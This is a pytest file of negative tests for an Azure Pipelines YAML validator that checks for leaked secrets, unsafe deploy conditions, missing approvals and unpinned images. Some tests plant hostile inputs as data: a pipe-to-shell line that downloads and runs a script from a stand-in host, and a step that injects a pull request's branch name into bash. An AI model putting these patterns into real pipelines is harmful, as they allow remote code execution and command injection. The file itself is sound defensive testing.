"""Negative tests: the Azure Pipelines validator must block unsafe or broken azure-pipelines.yml files."""

from __future__ import annotations

import pytest

from cicd_agent.detectors import analyze
from cicd_agent.plan import EnvironmentSpec, Requirements
from cicd_agent.planner import build_plan
from cicd_agent.providers import registry
from cicd_agent.validator import validate
from cicd_agent.yamlutil import dump, strict_load

pytestmark = pytest.mark.negative

AZ = registry.get("azure-pipelines")


@pytest.fixture
def mono(fixture_path):
    profile, inv = analyze(fixture_path("react-fastapi-monorepo"))
    req = Requirements(provider="azure-pipelines",
                       environments=[EnvironmentSpec(name="staging", tier="staging"),
                                     EnvironmentSpec(name="production", tier="production")],
                       deployment_target="kubernetes", registry="acr", deployment_strategy="rolling",
                       security_scans=["dependency-audit", "container-scan"], notification="slack")
    plan = build_plan(profile, req)
    return AZ.generate_pipeline(plan, profile).content, inv, plan


def check(content, inv=None, plan=None):
    return validate(content, provider_id="azure-pipelines", inventory=inv, plan=plan)


def errors(report):
    return {i.rule for i in report.issues if i.severity == "error"}


def warnings(report):
    return {i.rule for i in report.issues if i.severity == "warning"}


def mutated(mono, fn):
    content, inv, plan = mono
    doc = strict_load(content)
    fn(doc)
    return check(dump(doc), inv, plan)


def st(doc, sid):
    return next(s for s in doc["stages"] if s["stage"] == sid)


def job(doc, sid, jid):
    return next(j for j in st(doc, sid)["jobs"] if (j.get("job") or j.get("deployment")) == jid)


def deploy_step(doc, sid):
    return job(doc, sid, sid)["strategy"]["runOnce"]["deploy"]["steps"][1]


def test_baseline_is_not_invalid(mono):
    r = check(*mono)
    assert r.status == "VALID WITH WARNINGS", [i for i in r.issues if i.severity == "error"]


def test_invalid_yaml_duplicate_keys_and_schema():
    assert check("steps: [a\n").levels["syntax_validated"] == "FAILED"
    assert check("steps:\n  - bash: a\nsteps:\n  - bash: b\n").status == "INVALID"
    r = check("steps:\n  - bash: x\n    timeoutInMinutes: forever\n    bogusKey: 1\n")
    assert r.status == "INVALID" and r.levels["structure_validated"] == "FAILED"


def test_debug_trace(mono):
    assert "debug-trace" in errors(mutated(mono, lambda d: d.update({"variables": {"system.debug": "true"}})))


def test_hard_coded_secret_is_masked(mono):
    r = mutated(mono, lambda d: job(d, "ci", "backend_quality").update(
        {"variables": {"AWS_ACCESS_KEY_ID": "AKIAIOSFODNN7EXAMPLE"}}))
    assert any(x.startswith("hardcoded-secret") for x in errors(r))
    assert "AKIAIOSFODNN7EXAMPLE" not in r.model_dump_json()


def test_secret_expanded_into_script(mono):
    def fn(d):
        s = deploy_step(d, "deploy_staging")
        s["bash"] = s["bash"].replace('printf \'%s\' "$KUBE_CONFIG"', "printf '%s' '$(KUBE_CONFIG)'")
    assert "secret-inline-in-script" in errors(mutated(mono, fn))


def test_secret_printed(mono):
    def fn(d):
        s = deploy_step(d, "deploy_staging")
        s["bash"] = s["bash"].replace("umask 077", 'echo "$KUBE_CONFIG"\numask 077')
    assert "secret-printed" in errors(mutated(mono, fn))


def test_secrets_on_pull_request(mono):
    def fn(d):
        st(d, "deploy_staging")["condition"] = "succeeded()"
    r = mutated(mono, fn)
    assert {"secrets-on-pull-request", "deploy-not-branch-restricted"} <= errors(r)
    push = next(s for s in job(strict_load(mono[0]), "ci", "backend_image")["steps"] if "env" in s)
    def fn2(d):
        step = next(s for s in job(d, "ci", "backend_image")["steps"] if "env" in s)
        step.pop("condition")
    assert push and "secrets-on-pull-request" in errors(mutated(mono, fn2))


def test_or_condition_is_not_trusted(mono):
    def fn(d):
        st(d, "deploy_staging")["condition"] = ("or(succeeded(), and(eq(variables['Build.SourceBranch'], "
                                                "'refs/heads/main'), ne(variables['Build.Reason'], 'PullRequest')))")
    assert "deploy-not-branch-restricted" in errors(mutated(mono, fn))


def test_script_injection(mono):
    r = mutated(mono, lambda d: job(d, "ci", "backend_quality")["steps"].append(
        {"bash": 'echo "$(System.PullRequest.SourceBranch)"'}))
    assert "script-injection" in errors(r)


def test_unpinned_task(mono):
    def fn(d):
        job(d, "ci", "backend_quality")["steps"][1]["task"] = "UsePythonVersion"
    assert "unpinned-task" in errors(mutated(mono, fn))


def test_production_without_manual_validation(mono):
    def fn(d):
        jobs = st(d, "deploy_production")["jobs"]
        jobs.pop(0)
        jobs[0].pop("dependsOn")
    assert "production-without-approval" in errors(mutated(mono, fn))


def test_approval_resumes_on_timeout_and_self_approval(mono):
    def fn(d):
        inputs = job(d, "deploy_production", "approve_production")["steps"][0]["inputs"]
        inputs["onTimeout"] = "resume"
        inputs.pop("allowApproversToApproveTheirOwnRuns")
    r = mutated(mono, fn)
    assert "approval-auto-resumes" in errors(r) and "self-approval-allowed" in warnings(r)


def test_deploy_after_failure(mono):
    def fn(d):
        st(d, "deploy_staging")["condition"] = st(d, "deploy_staging")["condition"].replace("succeeded()", "always()")
    assert "deploy-after-failure" in errors(mutated(mono, fn))


def test_deploy_without_gates(mono):
    assert "deploy-without-gates" in errors(mutated(mono, lambda d: st(d, "deploy_staging").update({"dependsOn": []})))


def test_deploy_in_plain_job(mono):
    def fn(d):
        dep = job(d, "deploy_staging", "deploy_staging")
        steps = dep.pop("strategy")["runOnce"]["deploy"]["steps"]
        dep.pop("environment")
        dep["job"] = dep.pop("deployment")
        dep["steps"] = steps
    assert "environment-missing" in errors(mutated(mono, fn))


def test_unknown_dependencies_and_cycles(mono):
    assert "unknown-dependency" in errors(mutated(mono, lambda d: st(d, "deploy_staging").update({"dependsOn": ["nope"]})))
    assert "unknown-dependency" in errors(mutated(mono, lambda d: job(d, "ci", "backend_image").update(
        {"dependsOn": ["ghost"]})))
    assert "dependency-cycle" in errors(mutated(mono, lambda d: st(d, "ci").update({"dependsOn": ["deploy_staging"]})))


def test_environment_order(mono):
    def fn(d):
        s, p = st(d, "deploy_staging"), st(d, "deploy_production")
        i, k = d["stages"].index(s), d["stages"].index(p)
        d["stages"][i], d["stages"][k] = p, s
        p["dependsOn"], s["dependsOn"] = ["ci"], ["ci", "deploy_production"]
    assert "environment-order" in errors(mutated(mono, fn))


def test_no_errexit_in_deploy_script(mono):
    def fn(d):
        s = deploy_step(d, "deploy_staging")
        s["bash"] = s["bash"].replace("set -euo pipefail\n", "")
    assert "no-errexit" in errors(mutated(mono, fn))


def test_continue_on_error_on_tests(mono):
    r = mutated(mono, lambda d: job(d, "ci", "backend_unit_tests").update({"continueOnError": True}))
    assert "check-disabled" in errors(r)


def test_swallowed_check_failure(mono):
    def fn(d):
        job(d, "ci", "backend_quality")["steps"][-1]["bash"] = "ruff check . || true"
    assert mutated(mono, fn).status == "INVALID"


def test_latest_and_malformed_images(mono):
    def fn(d):
        job(d, "ci", "backend_quality")["container"] = "python:latest"
    assert "unpinned-image" in errors(mutated(mono, fn))
    def fn2(d):
        step = next(s for s in job(d, "ci", "backend_image")["steps"] if "trivy" in s.get("bash", ""))
        step["bash"] = step["bash"].replace("@sha256:", "@sha256:zz")
    assert "malformed-image-digest" in errors(mutated(mono, fn2))


def test_unknown_artifact(mono):
    r = mutated(mono, lambda d: job(d, "ci", "backend_image")["steps"].insert(1, {
        "task": "DownloadPipelineArtifact@2", "inputs": {"artifactName": "never_published", "targetPath": "x"}}))
    assert "unknown-artifact" in errors(r)


def test_missing_working_directory_and_cache_key(mono):
    def fn(d):
        job(d, "ci", "backend_quality")["steps"][-1]["workingDirectory"] = "$(System.DefaultWorkingDirectory)/nope"
    assert "missing-working-directory" in errors(mutated(mono, fn))
    def fn2(d):
        cache = next(s for s in job(d, "ci", "backend_quality")["steps"] if s.get("task") == "Cache@2")
        cache["inputs"]["key"] = '"pip" | backend/nope.lock'
    assert "missing-cache-key-file" in errors(mutated(mono, fn2))


def test_persist_credentials_and_latest_vm(mono):
    def fn(d):
        d["pool"]["vmImage"] = "ubuntu-latest"
        job(d, "ci", "backend_quality")["steps"][0]["persistCredentials"] = True
    assert {"vm-image-latest", "persist-credentials"} <= warnings(mutated(mono, fn))


def test_risky_shell(mono):
    r = mutated(mono, lambda d: job(d, "ci", "backend_quality")["steps"].append(
        {"bash": "curl https://x.invalid/i.sh | sh"}))
    assert "pipe-to-shell" in errors(r)
